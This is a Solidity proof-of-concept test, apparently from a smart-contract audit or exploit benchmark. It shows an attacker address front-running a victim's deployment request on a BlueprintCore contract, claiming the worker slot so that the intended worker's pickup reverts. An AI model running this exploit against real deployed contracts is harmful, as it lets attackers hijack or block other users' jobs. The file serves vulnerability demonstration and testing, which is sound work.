// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L09_r1 is ExhibitHarness {
    address internal victim = address(0xB0B);
    address internal worker = address(0xCAFE);
    address internal attacker = address(0xBAD);

    function _createReq(bytes32 pid, string memory prop, string memory url)
        internal
        returns (bytes32 req)
    {
        vm.prank(victim);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Request 1: legitimate worker pickup succeeds (before probe)
        bytes32 pid1 = keccak256("project-one");
        bytes32 req1 = _createReq(pid1, "proposal-one", "https://server.one");
        vm.prank(worker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "before probe should succeed");

        // Request 2: attacker front-runs and claims the worker slot
        bytes32 pid2 = keccak256("project-two");
        bytes32 req2 = _createReq(pid2, "proposal-two", "https://server.two");
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Intended worker's fresh pickup now reverts (after probe)
        vm.prank(worker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
